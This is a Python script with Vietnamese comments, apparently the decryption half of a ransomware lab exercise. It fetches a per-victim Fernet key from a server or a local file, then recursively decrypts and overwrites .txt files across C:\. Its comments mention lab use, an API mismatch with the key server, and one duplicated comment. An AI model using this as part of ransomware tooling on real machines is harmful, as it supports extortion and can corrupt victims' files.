from cryptography.fernet import Fernet#import lớp Fernet để giải mã (và mã hoá). Fernet dùng AES + HMAC và xử lý token (timestamp, nonce...) dưới dạng base64 bytes.
import os#module thao tác hệ thống file, dùng os.path, os.walk, v.v.
import requests#thư viện HTTP để gửi/nhận request (ở đây dùng để lấy key từ server).

# --- CẤU HÌNH ---
server_ip = "192.168.1.26"   # #địa chỉ server sẽ gọi để lấy key (trong lab thường là máy Kali).
victim_id = "win10-test"     # định danh nạn nhân, dùng để server biết trả key nào
root_path = r"C:\\"           # đường dẫn gốc để bắt đầu duyệt; chú ý: quét C:\ có thể ảnh hưởng toàn hệ thống — trong lab hãy đổi thành thư mục test như r".\lab_test".
key_file = "victim.key"      # đường dẫn gốc để bắt đầu duyệt; chú ý: quét C:\ có thể ảnh hưởng toàn hệ thống — trong lab hãy đổi thành thư mục test như r".\lab_test".
# ----------------

# --- Load key ---
if os.path.exists(key_file):#kiểm tra xem file victim.key có tồn tại không.
    with open(key_file, "rb") as f:#Nếu có: with open(key_file, "rb") as f: key = f.read() — đọc nội dung file (bytes) vào biến key
        key = f.read()
else:
    # Nếu không có key cục bộ thì lấy từ server
    r = requests.get(f"http://{server_ip}:5000/get_key/{victim_id}")#gửi GET tới URL http://<server_ip>:5000/get_key/<victim_id>.
    key = r.text.encode()#lấy phần body trả về (r.text, chuỗi) và chuyển về bytes bằng .encode() để phù hợp với Fernet (Fernet dùng bytes key).
    with open(key_file, "wb") as f:#lưu key về file victim.key để lần sau có thể nạp nhanh.
        f.write(key)
#trong server bạn đưa trước đó, endpoint get_key là dạng GET /get_key?victim_id=... (query param), không phải /get_key/<victim_id>. Nếu server chạy như file bạn gửi trước, URL ở client sẽ không đúng và server có thể trả 404. (Bạn cần đảm bảo cả 2 phía dùng cùng định dạng API.)
cipher = Fernet(key)
#lưu key về file victim.key để lần sau có thể nạp nhanh.
# --- Giải mã tất cả file .txt ---
for folder, subdirs, files in os.walk(root_path):#dùng os.walk duyệt đệ quy toàn bộ cây thư mục bắt đầu từ root_path.
    for filename in files:#ặp qua từng file trong thư mục hiện tại.
        if filename.lower().endswith(".txt"):#lọc chỉ xử lý file có đuôi .txt (không phân biệt hoa thường).
            file_path = os.path.join(folder, filename)#tạo đường dẫn file tuyệt đối/đầy đủ.
            try:#block để bảo vệ các lỗi I/O hoặc lỗi giải mã:
                with open(file_path, "rb") as f:#dọc nội dung file (được giả định là ciphertext bytes).
                    encrypted = f.read()
                decrypted = cipher.decrypt(encrypted)#ố gắng giải mã:

#Nếu encrypted không phải là token do Fernet.encrypt() tạo, hoặc nếu token bị sửa, hoặc nếu key sai, cipher.decrypt() sẽ raise InvalidToken (một exception từ thư viện cryptography).
                with open(file_path, "wb") as f:
                    f.write(decrypted)#ghi đè file bằng dữ liệu giải mã (bytes gốc).
                print(f"[+] File TXT đã giải mã: {file_path}")
            except Exception as e:#bắt tất cả lỗi (I/O, InvalidToken, permission, file locked...). Khi lỗi, in thông báo và continue để xử lý file tiếp theo.
                print(f"[!] Bỏ qua file {file_path}: {e}")
                continue

print("[+] Hoàn tất giải mã tất cả file .txt.")